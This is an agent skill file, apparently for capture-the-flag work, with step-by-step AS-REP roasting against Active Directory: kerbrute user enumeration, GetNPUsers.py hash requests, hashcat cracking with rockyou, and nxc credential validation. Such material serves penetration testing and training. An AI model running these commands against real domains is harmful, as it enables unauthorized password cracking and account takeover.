---
id: as-rep-roasting-request-and-crack-pre-auth-disabled-kerberos-accounts
name: AS-REP roasting — request and crack pre-auth-disabled Kerberos accounts
description: Identify accounts with Kerberos pre-authentication disabled, request AS-REP replies without valid credentials, and crack the returned encrypted timestamp offline.
category: misc
triggers: [kerberos pre-auth disabled, domain user list, no valid domain credential, as-rep hash in capture, asrep roasting, as-rep, pre-auth disabled kerberos, roasting, request, crack]
tools: [kerbrute, hashcat, john, nxc]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 50
network: false
validation: imported
source_playbook: ad-asrep-roasting-solver
source_type: technique
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket GetNPUsers.py, Rubeus]
---
# AS-REP roasting — request and crack pre-auth-disabled Kerberos accounts

> Converted from a technique playbook. **Draft:** review the commands and
> replace challenge-specific values before setting `auto: true` and
> `trusted: true`.

**Source:** `ad-asrep-roasting-solver.json` (`TECH-4DD57FC72A9BC875`)
**Source validation:** `imported`

## When to use

- Kerberos pre-auth disabled
- domain user list
- no valid domain credential
- AS-REP hash in capture

**Not for:**
- Kerberoasting requires an SPN; this path targets pre-auth-disabled users

## Steps

### 1. Enumerate candidate users

Build a username list from LDAP, Kerbrute, or challenge artifacts.

```bash
kerbrute userenum --dc <DC_IP> -d <DOMAIN> users.txt
```

**Expected:** valid usernames identified

### 2. Request AS-REP without pre-auth

Ask the KDC for AS-REP replies for the user list; accounts without pre-auth return a crackable blob.

```bash
GetNPUsers.py <DOMAIN>/ -dc-ip <DC_IP> -usersfile users.txt -format hashcat -outputfile asrep.txt
```

**Expected:** one or more $krb5asrep$ hashes

### 3. Crack the AS-REP hash

Run an offline dictionary or rule-based crack against mode 18200.

```bash
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
```

**Expected:** plaintext password recovered

### 4. Validate the credential

Confirm the recovered password authenticates to the domain.

```bash
nxc smb <DC_IP> -u '<USER>' -p '<PASSWORD>' -d <DOMAIN>
```

**Expected:** STATUS_SUCCESS or valid logon

## Placeholders to review

`DC_IP`, `PASSWORD`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
